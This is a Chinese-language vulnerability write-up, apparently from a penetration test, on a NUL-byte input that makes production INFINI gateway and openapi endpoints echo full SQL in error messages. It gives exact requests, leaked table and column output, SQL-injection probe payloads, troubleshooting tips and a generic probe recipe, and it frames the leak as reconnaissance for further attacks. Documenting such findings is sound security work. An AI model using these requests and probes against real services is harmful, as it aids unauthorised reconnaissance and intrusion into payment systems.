# INFINI 生产 invoice 导出接口 + openapi payment/list —— NUL 字节触发未包装 pq 错误，回显完整 SQL

## 一、前置条件

1. **gateway 侧**：任意已登录业务组织会话（浏览器登录 business.infini.money 后拿到的 `access_token` Cookie）。无需管理员/特殊权限。
2. **openapi 侧**：一个已注册商户的 Ed25519 API Key，按 **INFINI-OPENAPI-V2 七段规范**签名；规范公开在
   `https://developer.infini.money/_spec/apis/acquiring.json`，可零成本拿到全部端点与参数名。
3. 目标为生产：`https://gateway.infini.money`、`https://openapi.infini.money`。
4. 请求需加 `--noproxy '*'` 直连（或确认代理未改写 query），`%00` 必须原样到达后端，不能被二次编码成 `%2500`。

## 二、请求

### A. invoice 服务导出接口（Cookie 鉴权）

```
GET /invoice/api/v1/invoices/export?query=%00 HTTP/1.1
Host: gateway.infini.money
Cookie: access_token=<业务组织会话>
Origin: https://business.infini.money
```

```
GET /invoice/api/v1/customers/export?query=%00 HTTP/1.1
Host: gateway.infini.money
Cookie: access_token=<业务组织会话>
```

变体：`?ids=%00` → 回显 `("id" IN('\u0000'))` 版本；`query` 换 `name`/`email` 等搜索参数同样触发。

### B. openapi 商户接口（Ed25519 签名）

```
GET /v2/acquiring/payment/list?order_id=%00 HTTP/1.1
Host: openapi.infini.money
X-API-Key-ID: <API_KEY_ID>
X-API-Timestamp: <unix 秒>
X-API-Nonce: <16 字节 base64url，每次新生成>
Digest: SHA-256=<base64(sha256(空 body))>
Authorization: Ed25519 signature="<按七段规范签名后的 base64>"
```

## 三、命中回显

### A1. /invoice/api/v1/invoices/export?query=%00

```json
HTTP/2 200
{"code":500,"message":"Database operation failed: apply search filters: SELECT \"name\",\"id\" FROM \"customers\" WHERE ((\"user_id\"='<USER_ID>' AND \"deleted_at\"=0) AND (\"name\" LIKE '%\u0000%')) AND \"deleted_at\"=0: pq: invalid byte sequence for encoding \"UTF8\": 0x00"}
```

泄露：`customers` 表列（name/id）、租户过滤列 `user_id`、软删标志 `deleted_at`、搜索过滤以 `LIKE '%<val>%'` 形态拼在 WHERE 内。

### A2. /invoice/api/v1/customers/export?query=%00

```json
HTTP/2 200
{"code":500,"message":"SELECT COUNT(1) FROM \"customers\" WHERE ((\"org_id\"='<ORG_ID>') AND (name LIKE '%\u0000%' OR email LIKE '%\u0000%')) AND \"deleted_at\"=0: pq: invalid byte sequence for encoding \"UTF8\": 0x00"}
```

泄露：`org_id` 这张表的租户键、`email` 过滤字段、导出走 COUNT 再分页的实现形态。

### A3. /invoice/api/v1/customers/export?ids=%00

```json
{"code":500,"message":"... FROM \"customers\" WHERE (\"id\" IN('\u0000')) AND \"deleted_at\"=0: pq: ..."}
```

泄露：两种导出分别用「搜索过滤」与「id 集合」两条查询路径。

### B. /v2/acquiring/payment/list?order_id=%00

```json
HTTP/2 200
{"code":52,"message":"SELECT \"id\",\"merchant_id\",\"order_id\",…(共 32 列)…,\"acquiring_fee_policy_snapshot\" FROM \"orders\" WHERE \"merchant_id\"='<MERCHANT_ID>' AND \"order_id\"='\u0000' LIMIT 1: pq: invalid byte sequence for encoding \"UTF8\": 0x00"}
```

泄露：`orders` 表 32 个列名及顺序（含金额/费率/状态类字段与 `acquiring_fee_policy_snapshot`）、WHERE 强制 `merchant_id` 的租户隔离写法、`LIMIT 1` 单条查询形态。

## 四、判据

**成立**：HTTP 200，`message` 中出现完整 `SELECT ... FROM "customers"|"orders" WHERE ...`，列名为双引号包裹，结尾紧跟 `: pq: invalid byte sequence for encoding "UTF8": 0x00`。code 可能为 500（invoice 服务）或 52（openapi）。

**判死注入的阴性对照（必做三包）**：

| 载荷 | 结果 |
|---|---|
| `query='` | `{"code":0,"data":{"invoices":[],"total_count":0}}`，无语法错 |
| `query=' OR '1'='1`（URL 编码） | 仍 code 0 / total_count=0，无布尔分叉 |
| `query=pg_sleep(3)` | 响应耗时 0.05s，无延时 |

三者均无分叉 ⇒ 查询为**参数化**，本条仅为错误信息泄露。若对照时出现报错回显或布尔/延时差异，则升级为 SQL 注入，应按 sqli 另立条目（本条已把该路线判死，不要再投 sqlmap）。

**租户隔离**：WHERE 内强制 `org_id` / `user_id` / `merchant_id`，换用其他组织的 id 只得到空结果或 40401，不是 IDOR。

## 五、影响

- low：只泄露后端表结构与查询实现、以及自身租户 id；不足以直接越权读取数据。
- 但对后续渗透价值高：一次请求即可拿到资金域数据模型（customers / orders 含费率快照），为其它端点的参数探测与跨端点 IDOR 对照提供字典。

## 六、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 302 / 401 | 会话过期，或落到 Cloudflare Access 登录页；重登 business.infini.money 取 `access_token` |
| 200 但 message 里无 SQL | 该服务已加错误包装（只剩 "Database operation failed" 无冒号内容） |
| openapi 401 / signature mismatch | 七段拼接顺序或大小写错、Digest 的 base64 填充被吞、Nonce 复用、时间戳偏差超容差 |
| 参数被正常处理、无编码错误 | `%00` 被编码成 `%2500`；改用原始 query 串或先本地构造完整 URL |
| 404 / 405 | 端点未上线，或该 Key 无对应权限（文档披露 ≠ 生产已发布） |

## 七、泛化

Go + GORM + pq 服务的错误脱敏缺失探针（任意字符串/ID 参数，三包即可判定）：

1. `%00` → `pq: invalid byte sequence for encoding "UTF8": 0x00`
2. `%ff`（非法 UTF-8）→ 同类编码错误
3. uuid 列传非 UUID → `pq: invalid input syntax for type uuid`

成因多为 handler 里 `fmt.Errorf("failed to query xxx: %w", err)` 后再把整个 err 塞进 JSON `message` 返回，GORM 生成的 SQL 原文随错误一起吐出。**新上线端点最常漏这层脱敏**，顺序应是：公开 spec 找新端点 → 最便宜的非法输入测错误包装 → 再考虑注入。

相关条目：KB 559（openapi subscription/invoice/checkout，subscription_invoice 表）、KB 560（gateway-sandbox 未认证 paymentlink/info，payment_links 表）。服务、端点、表均不同，本条独立成条；三条合看可拼出完整资金域模型。
